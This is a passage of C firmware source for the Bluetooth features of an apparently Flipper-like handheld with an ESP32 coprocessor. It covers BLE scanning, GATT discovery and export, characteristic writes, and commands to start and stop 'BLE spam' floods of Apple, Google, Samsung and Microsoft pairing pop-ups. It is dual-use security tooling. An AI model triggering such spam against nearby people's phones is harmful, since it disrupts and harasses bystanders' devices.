/*
*
* m1_bt.c
*
* Source for M1 bluetooth (NimBLE binary SPI protocol)
*
* M1 Project
*
*/

/*************************** I N C L U D E S **********************************/

#include <stdint.h>
#include <stdbool.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include "stm32h5xx_hal.h"
#include "main.h"
#include "m1_bt.h"
#include "m1_esp32_hal.h"
#include "m1_esp32_hal_lifecycle.h"
#include "m1_esp32_cmd.h"
#include "m1_virtual_kb.h"
#include "ff.h"
#include "m1_compile_cfg.h"
#include "m1_esp32_caps.h"
#include "m1_display.h"
#include "m1_lcd.h"
#include "m1_button_bar.h"
#include "m1_scene.h"
#include "esp32_feature_map.h"
#include "m1_esp32_rpc.h"
#include "m1_esp32_rpc_features.h"
#include "ble_signal_finder.h"
#include "ble_scan_state.h"
#include "ble_detector.h"
#include "ble_findmy.h"
#include "m1_rng.h"
#include "m1_tasks.h"

/*************************** D E F I N E S ************************************/

#define M1_LOGDB_TAG            "BLE"

#define M1_GUI_ROW_SPACING      1

#define BLE_SCAN_TIMEOUT_MS     8000
#define BLE_CMD_TIMEOUT_MS      2000
#define BLE_SPAM_AT_TIMEOUT     5       /* seconds — AT+M1BLESPAM response */
#define BLE_NEXT_TIMEOUT_MS     1000
#define BLE_GATT_TIMEOUT_MS     22000

#define BLE_DEV_MAX             32
#define BLE_GATT_MAX            64
#define BLE_ADV_NAME_MAX        29
#define BLE_CFG_FILE            "bt.cfg"
#define BLE_LOG_DIR             "bt"
#define BLE_GATT_FILE           "bt/gatt.csv"
#define BLE_GATT_NOTIFY_FILE    "bt/gatt_notify.csv"

/* NimBLE GATT characteristic property bits (see SiN360 firmware). */
#define BLE_GATT_CHR_F_READ     0x02
#define BLE_GATT_CHR_F_WRITE_NR 0x04
#define BLE_GATT_CHR_F_WRITE    0x08
#define BLE_GATT_CHR_F_NOTIFY   0x10
#define BLE_GATT_CHR_F_INDICATE 0x20

/* Flags byte for CMD_BLE_GATT_WRITE: bit 0 = write-without-response. */
#define BLE_GATT_WRITE_NO_RSP   0x01

//************************** S T R U C T U R E S *******************************

typedef struct {
    uint8_t  addr[6];
    uint8_t  addr_type;
    int8_t   rssi;
    char     name[30];
    char     addr_str[18]; /* "XX:XX:XX:XX:XX:XX" */
} ble_dev_t;

/* One row of the GATT discovery result table.
 *  type      1 = service, 2 = characteristic, 3 = descriptor.
 *  handle1   service start handle (svc) / characteristic def handle (chr) /
 *            descriptor handle (dsc).
 *  handle2   service end handle (svc) / characteristic value handle (chr) /
 *            owning characteristic value handle (dsc).
 *  props     characteristic property bits (BLE_GATT_CHR_F_*); valid only when
 *            type == 2.
 *  uuid      raw UUID bytes (LE) — 2, 4, or 16 bytes.
 *  value     short read-cache of the characteristic / descriptor value (up to
 *            16 bytes) when the peer responded to a read during discovery. */
typedef struct {
    uint8_t  type;
    uint16_t handle1;
    uint16_t handle2;
    uint8_t  props;
    uint8_t  uuid_len;
    uint8_t  uuid[16];
    uint8_t  value_len;
    uint8_t  value[16];
} ble_gatt_entry_t;

/* One notification / indication delivered by CMD_BLE_GATT_NOTIF. */
typedef struct {
    uint16_t handle;
    uint8_t  indication; /* 0 = notify, 1 = indicate */
    uint8_t  value_len;
    uint8_t  value[55];
} ble_gatt_notify_t;

/***************************** V A R I A B L E S ******************************/

static ble_dev_t *ble_list = NULL;
static uint16_t ble_count = 0;
static uint16_t ble_view_idx = 0;
static char ble_adv_name[BLE_ADV_NAME_MAX + 1] = "SiN360-M1";
static bool ble_adv_name_loaded = false;
static ble_gatt_entry_t ble_gatt_list[BLE_GATT_MAX];
static uint16_t ble_gatt_count = 0;
static uint16_t ble_gatt_view_idx = 0;

/********************* F U N C T I O N   P R O T O T Y P E S ******************/

void menu_bluetooth_init(void);
void bluetooth_config(void);
void bluetooth_scan(void);
void bluetooth_advertise(void);
void ble_gatt_discovery(void);

static void ble_list_free(void);
static uint16_t ble_list_print(bool up_dir);

/* AT command transport — provided by esp_app_main.c (RTOS SPI-AT task) */
extern uint8_t spi_AT_send_recv(const char *at_cmd, char *out_buf,
                                int out_buf_size, int timeout_sec);
extern bool get_esp32_main_init_status(void);
extern void esp32_main_init(void);

/*============================================================================*/
/* AT+M1BLESPAM mode constants (dag T-800 ESP32 firmware)                    */
/*                                                                           */
/* mode bitmask:  1 = Apple, 2 = Google, 4 = Microsoft, 7 = All, 0 = Stop   */
/*============================================================================*/
#define BLE_SPAM_AT_APPLE       1U
#define BLE_SPAM_AT_GOOGLE      2U
#define BLE_SPAM_AT_MICROSOFT   4U
#define BLE_SPAM_AT_ALL         7U
#define BLE_SPAM_AT_STOP        0U

/* Native brain BLE_SPAM_START modes (ble_spam_mode_t). */
#define BLE_SPAM_RPC_APPLE      0U
#define BLE_SPAM_RPC_FASTPAIR   1U
#define BLE_SPAM_RPC_SAMSUNG    2U
#define BLE_SPAM_RPC_SWIFTPAIR  3U
#define BLE_SPAM_RPC_ALL        4U

/**
 * @brief  True when the negotiated ESP32 transport is AT text commands.
 */
static inline bool ble_use_at_path(void)
{
    m1_esp32_ensure_init();
    return M1_ESP32_AT_ENABLE && m1_esp32_active_transport() == ESP32_TRANSPORT_AT;
}

/**
 * @brief  Send AT+M1BLESPAM=<mode> to start/stop autonomous BLE spam on
 *         the ESP32.  The ESP32 runs the spam task internally — STM32 only
 *         sends start and stop commands.
 * @return true on success (response contains "OK"), false otherwise.
 */
static bool ble_spam_at_cmd(uint8_t mode)
{
    char at_cmd[32];
    char at_resp[64];

    if (m1_esp32_lifecycle_at_task_required(m1_esp32_active_transport()) &&
        !get_esp32_main_init_status())
        esp32_main_init();
    if (!get_esp32_main_init_status())
        return false;

    snprintf(at_cmd, sizeof(at_cmd), "AT+M1BLESPAM=%u\r\n", mode);
    (void)spi_AT_send_recv(at_cmd, at_resp, sizeof(at_resp),
                           BLE_SPAM_AT_TIMEOUT);
    return (strncmp(at_resp, "OK\r\n", 4) == 0 || strstr(at_resp, "\r\nOK\r\n") != NULL);
}

/*************** F U N C T I O N   I M P L E M E N T A T I O N ****************/

void menu_bluetooth_init(void)
{
    ;
}

static void ble_trim_line(char *s)
{
    size_t len;

    if (!s) return;
    len = strlen(s);
    while (len > 0 && (s[len - 1] == '\r' || s[len - 1] == '\n' || s[len - 1] == ' '))
    {
        s[len - 1] = '\0';
        len--;
    }
}

static bool ble_adv_name_valid_char(char c)
{
    return (c >= 32 && c <= 126);
}

static void ble_adv_name_set(const char *name)
{
    uint8_t out = 0;

    if (!name || name[0] == '\0') return;

    for (uint8_t i = 0; name[i] && out < BLE_ADV_NAME_MAX; i++)
    {
        if (ble_adv_name_valid_char(name[i]))
        {
            ble_adv_name[out++] = name[i];
        }
    }

    if (out > 0)
    {
        ble_adv_name[out] = '\0';
    }
}

static void ble_adv_name_load(void)
{
    FIL fil;
    char line[48];

    if (ble_adv_name_loaded) return;
    ble_adv_name_loaded = true;

    if (f_open(&fil, BLE_CFG_FILE, FA_READ) != FR_OK)
    {
        return;
    }

    while (f_gets(line, sizeof(line), &fil) != NULL)
    {
        ble_trim_line(line);
        if (strncmp(line, "adv_name=", 9) == 0)
        {
            ble_adv_name_set(&line[9]);
            break;
        }
    }

    f_close(&fil);
}

static void ble_adv_name_save(void)
{
    FIL fil;
    UINT bw;
    char line[48];

    if (f_open(&fil, BLE_CFG_FILE, FA_WRITE | FA_CREATE_ALWAYS) != FR_OK)
    {
        return;
    }

    snprintf(line, sizeof(line), "adv_name=%s\n", ble_adv_name);
    FRESULT wr = f_write(&fil, line, strlen(line), &bw);
    if (wr != FR_OK || bw != strlen(line))
        M1_LOG_W("BT", "BLE config write failed (err=%d)\r\n", wr);
    f_close(&fil);
}

static const char *ble_adv_name_get(void)
{
    ble_adv_name_load();
    return ble_adv_name;
}


/* ---- ESP32 init helper (same pattern as WiFi) ---- */
static void ble_ensure_esp32_ready(void)
{
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    if (!m1_esp32_get_init_status())
    {
        m1_esp32_init();
        m1_u8g2_firstpage();
        u8g2_DrawStr(&m1_u8g2, 6, 15, "Starting ESP32...");
        m1_u8g2_nextpage();

        HAL_GPIO_WritePin(ESP32_EN_GPIO_Port, ESP32_EN_Pin, GPIO_PIN_RESET);
        HAL_Delay(200);
        HAL_GPIO_WritePin(ESP32_EN_GPIO_Port, ESP32_EN_Pin, GPIO_PIN_SET);
        HAL_Delay(2000);
    }
}


static void ble_list_free(void)
{
    if (ble_list)
    {
        free(ble_list);
        ble_list = NULL;
    }
    ble_count = 0;
    ble_view_idx = 0;
}

static void ble_show_pending(const char *title, const char *line1, const char *line2)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 10, title);
    u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);
    u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
    if (line1) u8g2_DrawStr(&m1_u8g2, 2, 26, line1);
    if (line2) u8g2_DrawStr(&m1_u8g2, 2, 38, line2);
    m1_u8g2_nextpage();

    while (1)
    {
        ret = xQueueReceive(main_q_hdl, &q_item, portMAX_DELAY);
        if (ret == pdTRUE && q_item.q_evt_type == Q_EVENT_KEYPAD)
        {
            xQueueReceive(button_events_q_hdl, &btn, 0);
            if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
            {
                xQueueReset(main_q_hdl);
                break;
            }
        }
    }
}


/*============================================================================*/
/**
  * @brief Perform BLE scan using the binary SPI protocol
  * @retval Number of devices found, 0 on error
  */
/*============================================================================*/
static bool ble_scan_cancelled(const volatile bool *cancel_requested)
{
    return cancel_requested && *cancel_requested;
}

static uint16_t ble_do_scan_cancelable(const volatile bool *cancel_requested)
{
    m1_resp_t resp;
    int ret;

    ble_list_free();

    /* brain CD3 M1_RPC path */
    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC)
    {
        if (m1_esp32_rpc_ble_scan_start(5u) != M1_ESP32_RPC_OK)
            return 0;
        if (ble_scan_cancelled(cancel_requested))
            return 0;

        /* Call BLE_SCAN_RESULTS directly to parse variable-length name bytes.
         * Heap-allocated at M1_ESP32_RPC_RESP_PAYLOAD_MAX: the brain firmware
         * returns the whole device list in one response (see
         * m1_esp32_rpc_ble_scan_results() in m1_esp32_rpc_features.c), so the
         * small control-command M1_ESP32_RPC_CONTROL_PAYLOAD_MAX silently truncated
         * multi-device scans. */
        uint8_t *raw = (uint8_t *)malloc(M1_ESP32_RPC_RESP_PAYLOAD_MAX);
        uint16_t rlen;
        if (!raw)
            return 0;
        if (m1_esp32_rpc_call(M1_ESP32_RPC_BLE_SCAN_RESULTS, NULL, 0u,
                              raw, M1_ESP32_RPC_RESP_PAYLOAD_MAX, &rlen,
                              10u) != M1_ESP32_RPC_OK
            || rlen < 2u || ble_scan_cancelled(cancel_requested))
        {
            free(raw);
            return 0;
        }

        uint16_t total = (uint16_t)raw[0] | ((uint16_t)raw[1] << 8u);
        if (total > BLE_DEV_MAX) total = BLE_DEV_MAX;
        if (total == 0u) { free(raw); return 0; }

        ble_list = (ble_dev_t *)malloc(total * sizeof(ble_dev_t));
        if (!ble_list)
        {
            free(raw);
            return 0;
        }
        memset(ble_list, 0, total * sizeof(ble_dev_t));

        uint16_t off = 2u;
        const uint16_t PREFIX = 9u; /* addr[6] + type[1] + rssi[1] + name_len[1] */
        for (uint16_t i = 0u; i < total; i++)
        {
            if (ble_scan_cancelled(cancel_requested))
            {
                ble_list_free();
                free(raw);
                return 0;
            }
            if ((uint16_t)(off + PREFIX) > rlen)
                break;
            memcpy(ble_list[i].addr, &raw[off], 6u);
            ble_list[i].addr_type = raw[off + 6u];
            ble_list[i].rssi      = (int8_t)raw[off + 7u];
            uint8_t orig_nl = raw[off + 8u];
            off = (uint16_t)(off + PREFIX);
            uint8_t nl = orig_nl;
            if (nl > 29u) nl = 29u;
            if ((uint16_t)(off + orig_nl) > rlen)
                nl = (uint8_t)(rlen > off ? rlen - off : 0u);
            if (nl > 0u)
                memcpy(ble_list[i].name, &raw[off], nl);
            ble_list[i].name[nl] = '\0';
            off = (uint16_t)(off + orig_nl);
            snprintf(ble_list[i].addr_str, sizeof(ble_list[i].addr_str),
                     "%02X:%02X:%02X:%02X:%02X:%02X",
                     ble_list[i].addr[0], ble_list[i].addr[1], ble_list[i].addr[2],
                     ble_list[i].addr[3], ble_list[i].addr[4], ble_list[i].addr[5]);
            ble_count++;
        }
        free(raw);
        return ble_count;
    }

    /* BLE_SCAN_START blocks on ESP32 for ~5s (NimBLE scan duration) */
    ret = m1_esp32_simple_cmd(CMD_BLE_SCAN_START, &resp, BLE_SCAN_TIMEOUT_MS);
    if (ret != 0 || resp.status != RESP_OK)
    {
        M1_LOG_I(M1_LOGDB_TAG, "BLE scan start failed: ret=%d status=%d\n\r", ret, resp.status);
        return 0;
    }
    if (ble_scan_cancelled(cancel_requested))
        return 0;

    uint16_t count = resp.payload[0] | ((uint16_t)resp.payload[1] << 8);
    if (count == 0)
        return 0;

    if (count > BLE_DEV_MAX)
        count = BLE_DEV_MAX;

    ble_list = (ble_dev_t *)malloc(count * sizeof(ble_dev_t));
    if (!ble_list)
        return 0;

    memset(ble_list, 0, count * sizeof(ble_dev_t));

    for (uint16_t i = 0; i < count; i++)
    {
        if (ble_scan_cancelled(cancel_requested))
        {
            ble_list_free();
            return 0;
        }
        ret = m1_esp32_simple_cmd(CMD_BLE_SCAN_NEXT, &resp, BLE_NEXT_TIMEOUT_MS);
        if (ret != 0 || resp.status != RESP_OK || resp.payload_len < 9)
            break;
        if (ble_scan_cancelled(cancel_requested))
        {
            ble_list_free();
            return 0;
        }

        /* Unpack: [0]=rssi, [1]=addr_type, [2..7]=addr, [8]=name_len, [9..]=name */
        ble_list[i].rssi = (int8_t)resp.payload[0];
        ble_list[i].addr_type = resp.payload[1];
        memcpy(ble_list[i].addr, &resp.payload[2], 6);
        uint8_t name_len = resp.payload[8];
        if (name_len > 29) name_len = 29;
        if (name_len > 0)
            memcpy(ble_list[i].name, &resp.payload[9], name_len);
        ble_list[i].name[name_len] = '\0';

        snprintf(ble_list[i].addr_str, sizeof(ble_list[i].addr_str),
            "%02X:%02X:%02X:%02X:%02X:%02X",
            ble_list[i].addr[0], ble_list[i].addr[1], ble_list[i].addr[2],
            ble_list[i].addr[3], ble_list[i].addr[4], ble_list[i].addr[5]);

        ble_count++;
    }

    return ble_count;
}

static uint16_t ble_do_scan(void)
{
    return ble_do_scan_cancelable(NULL);
}


/*============================================================================*/
/**
  * @brief Display one BLE device from the list, scroll up/down
  */
/*============================================================================*/
static uint16_t ble_list_print(bool up_dir)
{
    char prn_msg[25];
    uint8_t y_offset;

    if (ble_count == 0 || !ble_list)
        return 0;

    if (up_dir)
    {
        if (ble_view_idx == 0)
            ble_view_idx = ble_count - 1;
        else
            ble_view_idx--;
    }
    else
    {
        ble_view_idx++;
        if (ble_view_idx >= ble_count)
            ble_view_idx = 0;
    }

    ble_dev_t *d = &ble_list[ble_view_idx];

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 10, "BLE Devices:");

    snprintf(prn_msg, sizeof(prn_msg), "%d/%d", ble_view_idx + 1, ble_count);
    u8g2_DrawStr(&m1_u8g2, M1_LCD_DISPLAY_WIDTH - 6 * M1_GUI_FONT_WIDTH,
        10, prn_msg);
    u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);

    y_offset = 14 + M1_GUI_FONT_HEIGHT - 1;

    /* Name or "(no name)" */
    if (d->name[0])
        u8g2_DrawStr(&m1_u8g2, 2, y_offset, d->name);
    else
        u8g2_DrawStr(&m1_u8g2, 2, y_offset, "(no name)");

    y_offset += M1_GUI_FONT_HEIGHT + M1_GUI_ROW_SPACING;

    /* Address */
    u8g2_DrawStr(&m1_u8g2, 2, y_offset, d->addr_str);
    y_offset += M1_GUI_FONT_HEIGHT;

    /* RSSI and address type */
    snprintf(prn_msg, sizeof(prn_msg), "RSSI:%ddBm Type:%d", d->rssi, d->addr_type);
    u8g2_DrawStr(&m1_u8g2, 2, y_offset, prn_msg);

    m1_u8g2_nextpage();

    return ble_count;
}


/*============================================================================*/
/*  GATT Discovery (NimBLE binary SPI client)                                 */
/*                                                                            */
/*  Imported from sincere360/M1_SiN360_ESP32 reference firmware.              */
/*  Uses CMD_BLE_GATT_START/NEXT/STOP/WRITE/SUB/NOTIF opcodes.  Runs as a     */
/*  blocking delegate behind the BtSceneGattDiscovery scene wrapper, which    */
/*  also handles ESP32 init/deinit and M1_ESP32_CAP_BLE_GATT gating.          */
/*============================================================================*/

/* -------- Hex / CSV helpers -------- */

static void ble_hex_encode(char *out, size_t out_len, const uint8_t *data, uint8_t data_len)
{
    static const char hex[] = "0123456789ABCDEF";
    size_t pos = 0;

    if (!out || out_len == 0) return;

    for (uint8_t i = 0; i < data_len && pos + 2 < out_len; i++)
    {
        out[pos++] = hex[(data[i] >> 4) & 0x0F];
        out[pos++] = hex[data[i] & 0x0F];
    }
    out[pos] = '\0';
}

static int ble_hex_value(char c)
{
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    return -1;
}

static uint8_t ble_hex_parse(const char *in, uint8_t *out, uint8_t out_len)
{
    int high = -1;
    uint8_t count = 0;

    if (!in || !out || out_len == 0) return 0;

    for (size_t i = 0; in[i] && count < out_len; i++)
    {
        int v = ble_hex_value(in[i]);
        if (v < 0) continue;

        if (high < 0)
        {
            high = v;
        }
        else
        {
            out[count++] = (uint8_t)((high << 4) | v);
            high = -1;
        }
    }

    return count;
}

static void ble_csv_quote_field(char *dst, const char *src, size_t dst_len)
{
    size_t pos = 0;

    if (!dst || dst_len == 0) return;
    if (dst_len < 3)
    {
        dst[0] = '\0';
        return;
    }

    dst[pos++] = '"';

    if (src)
    {
        for (size_t i = 0; src[i] && pos + 2 < dst_len; i++)
        {
            if (src[i] == '"')
            {
                dst[pos++] = '"';
                if (pos + 1 >= dst_len) break;
            }
            dst[pos++] = src[i];
        }
    }

    if (pos + 1 < dst_len)
    {
        dst[pos++] = '"';
    }
    else
    {
        pos = dst_len - 2;
        dst[pos++] = '"';
    }
    dst[pos] = '\0';
}

static bool ble_append_header_if_new(FIL *fil, const char *path, const char *header)
{
    FILINFO info;
    UINT bw;
    bool new_file = (f_stat(path, &info) != FR_OK || info.fsize == 0);

    if (f_open(fil, path, FA_WRITE | FA_OPEN_APPEND) != FR_OK)
    {
        return false;
    }

    if (new_file && header)
    {
        size_t hlen = strlen(header);
        if (f_write(fil, header, hlen, &bw) != FR_OK || bw != hlen)
        {
            f_close(fil);
            return false;
        }
    }

    return true;
}

/* -------- Wait-for-BACK helper (used by detail / pending screens) -------- */

static void ble_gatt_wait_back(void)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;

    while (1)
    {
        ret = xQueueReceive(main_q_hdl, &q_item, portMAX_DELAY);
        if (ret == pdTRUE && q_item.q_evt_type == Q_EVENT_KEYPAD)
        {
            xQueueReceive(button_events_q_hdl, &btn, 0);
            if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
            {
                xQueueReset(main_q_hdl);
                break;
            }
        }
    }
}

/* -------- GATT helpers -------- */

static void ble_uuid_to_text(const ble_gatt_entry_t *e, char *out, size_t out_len)
{
    if (!out || out_len == 0) return;

    if (e->uuid_len == 2)
    {
        uint16_t v = e->uuid[0] | ((uint16_t)e->uuid[1] << 8);
        snprintf(out, out_len, "UUID:%04X", v);
    }
    else if (e->uuid_len == 4)
    {
        uint32_t v = e->uuid[0] | ((uint32_t)e->uuid[1] << 8) |
            ((uint32_t)e->uuid[2] << 16) | ((uint32_t)e->uuid[3] << 24);
        snprintf(out, out_len, "UUID:%08lX", (unsigned long)v);
    }
    else if (e->uuid_len == 16)
    {
        snprintf(out, out_len, "UUID:%02X%02X%02X%02X...",
            e->uuid[15], e->uuid[14], e->uuid[13], e->uuid[12]);
    }
    else
    {
        snprintf(out, out_len, "UUID:unknown");
    }
}

static void ble_gatt_props_text(uint8_t props, char *out, size_t out_len)
{
    if (!out || out_len == 0) return;
    out[0] = '\0';
    if ((props & BLE_GATT_CHR_F_READ) && strlen(out) + 1 < out_len) strcat(out, "R");
    if ((props & BLE_GATT_CHR_F_WRITE) && strlen(out) + 1 < out_len) strcat(out, "W");
    if ((props & BLE_GATT_CHR_F_WRITE_NR) && strlen(out) + 1 < out_len) strcat(out, "w");
    if ((props & BLE_GATT_CHR_F_NOTIFY) && strlen(out) + 1 < out_len) strcat(out, "N");
    if ((props & BLE_GATT_CHR_F_INDICATE) && strlen(out) + 1 < out_len) strcat(out, "I");
    if (out[0] == '\0')
    {
        strncpy(out, "-", out_len - 1);
        out[out_len - 1] = '\0';
    }
}

static void ble_gatt_export(const ble_dev_t *dev)
{
    FIL fil;
    UINT bw;
    char line[210];
    char name[70];
    char uuid_hex[33];
    char value_hex[33];

    if (!dev || ble_gatt_count == 0) return;

    f_mkdir(BLE_LOG_DIR);
    if (!ble_append_header_if_new(&fil, BLE_GATT_FILE,
        "target_addr,target_name,type,handle1,handle2,props,uuid_hex,value_hex\r\n"))
    {
        return;
    }

    ble_csv_quote_field(name, dev->name[0] ? dev->name : "*no name*", sizeof(name));
    for (uint16_t i = 0; i < ble_gatt_count; i++)
    {
        const ble_gatt_entry_t *e = &ble_gatt_list[i];
        const char *type = (e->type == 1) ? "svc" : (e->type == 2) ? "chr" : "dsc";
        ble_hex_encode(uuid_hex, sizeof(uuid_hex), e->uuid, e->uuid_len);
        ble_hex_encode(value_hex, sizeof(value_hex), e->value, e->value_len);
        int len = snprintf(line, sizeof(line),
            "%s,%s,%s,%04X,%04X,%02X,%s,%s\r\n",
            dev->addr_str, name, type, e->handle1, e->handle2,
            e->props, uuid_hex, value_hex);
        if (len > 0 && len < (int)sizeof(line))
        {
            if (f_write(&fil, line, len, &bw) != FR_OK || bw != (UINT)len)
                break;
        }
    }

    f_close(&fil);
}

static bool s_gatt_rpc_pending;
static uint32_t s_gatt_rpc_started;
static const ble_dev_t *s_gatt_rpc_dev;

static void ble_gatt_disconnect(void)
{
    s_gatt_rpc_pending = false;
    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC) {
        uint8_t resp;
        uint16_t rlen = 0;
        (void)m1_esp32_rpc_call(M1_ESP32_RPC_BLE_GATT_STOP, NULL, 0,
                                &resp, sizeof(resp), &rlen, 2u);
    } else {
        m1_resp_t resp;
        m1_esp32_simple_cmd(CMD_BLE_GATT_STOP, &resp, BLE_CMD_TIMEOUT_MS);
    }
}

static uint16_t ble_gatt_fetch_rpc(const ble_dev_t *dev)
{
    uint8_t req[7];
    memcpy(req, dev->addr, 6);
    req[6] = dev->addr_type;
    uint8_t resp[40];
    uint16_t rlen = 0;
    s_gatt_rpc_dev = dev;
    if (m1_esp32_rpc_call(M1_ESP32_RPC_BLE_GATT_START, req, sizeof(req),
                          resp, sizeof(resp), &rlen, 2u) != M1_ESP32_RPC_OK) {
        s_gatt_rpc_pending = false;
        ble_show_pending("GATT Discovery", "Connect/disc failed", "Try another device");
        return 0;
    }
    s_gatt_rpc_started = HAL_GetTick();
    s_gatt_rpc_pending = true;
    return 0;
}

static bool ble_gatt_poll_rpc(void)
{
    if (!s_gatt_rpc_pending)
        return true;

    uint8_t resp[40];
    uint16_t rlen = 0;
    if (HAL_GetTick() - s_gatt_rpc_started > 30000u) {
        s_gatt_rpc_pending = false;
        ble_gatt_count = 0;
    } else {
        m1_esp32_rpc_status_t st = m1_esp32_rpc_call(
            M1_ESP32_RPC_BLE_GATT_NEXT, NULL, 0, resp, sizeof(resp), &rlen, 2u);
        if (st != M1_ESP32_RPC_OK || rlen < 1) {
            s_gatt_rpc_pending = false;
            ble_gatt_count = 0;
        } else if (resp[0] == 0xFE) {
            return false;
        } else if (resp[0] == 0xFD || resp[0] == 0) {
            s_gatt_rpc_pending = false;
            if (resp[0] == 0xFD)
                ble_gatt_count = 0;
        } else if (rlen < 8) {
            s_gatt_rpc_pending = false;
            ble_gatt_count = 0;
        } else {
            ble_gatt_entry_t *e = &ble_gatt_list[ble_gatt_count];
            memset(e, 0, sizeof(*e));
            e->type = resp[0];
            e->handle1 = resp[1] | ((uint16_t)resp[2] << 8);
            e->handle2 = resp[3] | ((uint16_t)resp[4] << 8);
            e->props = resp[5];
            e->uuid_len = resp[6] > 16 ? 16 : resp[6];
            if (rlen < 7 + e->uuid_len) {
                s_gatt_rpc_pending = false;
                ble_gatt_count = 0;
            } else {
                memcpy(e->uuid, &resp[7], e->uuid_len);
                uint8_t pos = 7 + e->uuid_len;
                if (rlen > pos) {
                    e->value_len = resp[pos++];
                    if (e->value_len > sizeof(e->value)) e->value_len = sizeof(e->value);
                    if (rlen < pos + e->value_len) {
                        s_gatt_rpc_pending = false;
                        ble_gatt_count = 0;
                    } else {
                        memcpy(e->value, &resp[pos], e->value_len);
                    }
                }
                if (s_gatt_rpc_pending) {
                    ble_gatt_count++;
                    if (ble_gatt_count >= BLE_GATT_MAX)
                        s_gatt_rpc_pending = false;
                }
            }
        }
    }

    if (s_gatt_rpc_pending)
        return false;

    ble_gatt_export(s_gatt_rpc_dev);
    if (ble_gatt_count == 0) {
        ble_gatt_disconnect();
        ble_show_pending("GATT Discovery", "Connect/disc failed", "Try another device");
    }
    return true;
}

static uint16_t ble_gatt_fetch(const ble_dev_t *dev)
{
    m1_cmd_t cmd;
    m1_resp_t resp;
    int ret;
    uint16_t expected;

    ble_gatt_count = 0;
    ble_gatt_view_idx = 0;
    s_gatt_rpc_pending = false;

    if (!dev) return 0;
    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC)
        return ble_gatt_fetch_rpc(dev);

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 6, 15, "GATT Discovery");
    u8g2_DrawStr(&m1_u8g2, 6, 30, "Connecting...");
    u8g2_DrawXBMP(&m1_u8g2, M1_LCD_DISPLAY_WIDTH / 2 - 18 / 2,
        M1_LCD_DISPLAY_HEIGHT / 2 - 2, 18, 32, hourglass_18x32);
    m1_u8g2_nextpage();

    memset(&cmd, 0, sizeof(cmd));
    cmd.magic = M1_CMD_MAGIC;
    cmd.cmd_id = CMD_BLE_GATT_START;
    cmd.payload[0] = dev->addr_type;
    memcpy(&cmd.payload[1], dev->addr, 6);
    cmd.payload_len = 7;

    ret = m1_esp32_send_cmd(&cmd, &resp, BLE_GATT_TIMEOUT_MS);
    if (ret != 0 || resp.status != RESP_OK || resp.payload_len < 2)
    {
        ble_show_pending("GATT Discovery", "Connect/disc failed", "Try another device");
        return 0;
    }

    expected = resp.payload[0] | ((uint16_t)resp.payload[1] << 8);
    if (expected > BLE_GATT_MAX) expected = BLE_GATT_MAX;

    for (uint16_t i = 0; i < expected; i++)
    {
        ret = m1_esp32_simple_cmd(CMD_BLE_GATT_NEXT, &resp, BLE_NEXT_TIMEOUT_MS);
        if (ret != 0 || resp.status != RESP_OK || resp.payload_len < 7) break;
        if (resp.payload[0] == 0) break;

        ble_gatt_entry_t *e = &ble_gatt_list[ble_gatt_count];
        memset(e, 0, sizeof(*e));
        e->type = resp.payload[0];
        e->handle1 = resp.payload[1] | ((uint16_t)resp.payload[2] << 8);
        e->handle2 = resp.payload[3] | ((uint16_t)resp.payload[4] << 8);
        e->props = resp.payload[5];
        e->uuid_len = resp.payload[6];
        if (e->uuid_len > 16) e->uuid_len = 16;
        if (resp.payload_len >= 7 + e->uuid_len)
        {
            memcpy(e->uuid, &resp.payload[7], e->uuid_len);
        }
        uint8_t pos = 7 + e->uuid_len;
        if (resp.payload_len > pos)
        {
            e->value_len = resp.payload[pos++];
            if (e->value_len > sizeof(e->value)) e->value_len = sizeof(e->value);
            if (resp.payload_len >= pos + e->value_len)
            {
                memcpy(e->value, &resp.payload[pos], e->value_len);
            }
        }
        ble_gatt_count++;
    }

    ble_gatt_export(dev);
    if (ble_gatt_count == 0)
    {
        ble_gatt_disconnect();
    }
    return ble_gatt_count;
}

static bool ble_gatt_write_value(uint16_t handle, uint8_t flags,
    const uint8_t *value, uint8_t value_len)
{
    m1_cmd_t cmd;
    m1_resp_t resp;

    if (handle == 0 || !value || value_len == 0 || value_len > 56) return false;

    memset(&cmd, 0, sizeof(cmd));
    cmd.magic = M1_CMD_MAGIC;
    cmd.cmd_id = CMD_BLE_GATT_WRITE;
    cmd.payload[0] = handle & 0xFF;
    cmd.payload[1] = (handle >> 8) & 0xFF;
    cmd.payload[2] = flags;
    cmd.payload[3] = value_len;
    memcpy(&cmd.payload[4], value, value_len);
    cmd.payload_len = 4 + value_len;

    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC) {
        uint8_t rpc_resp;
        uint16_t rlen = 0;
        return m1_esp32_rpc_call(M1_ESP32_RPC_BLE_GATT_WRITE,
                                 cmd.payload, cmd.payload_len,
                                 &rpc_resp, sizeof(rpc_resp), &rlen, 6u) == M1_ESP32_RPC_OK;
    }
    return m1_esp32_send_cmd(&cmd, &resp, BLE_CMD_TIMEOUT_MS + 3000) == 0 &&
        resp.status == RESP_OK;
}

static bool ble_gatt_subscribe_handle(uint16_t handle, bool enable, uint8_t mode)
{
    m1_cmd_t cmd;
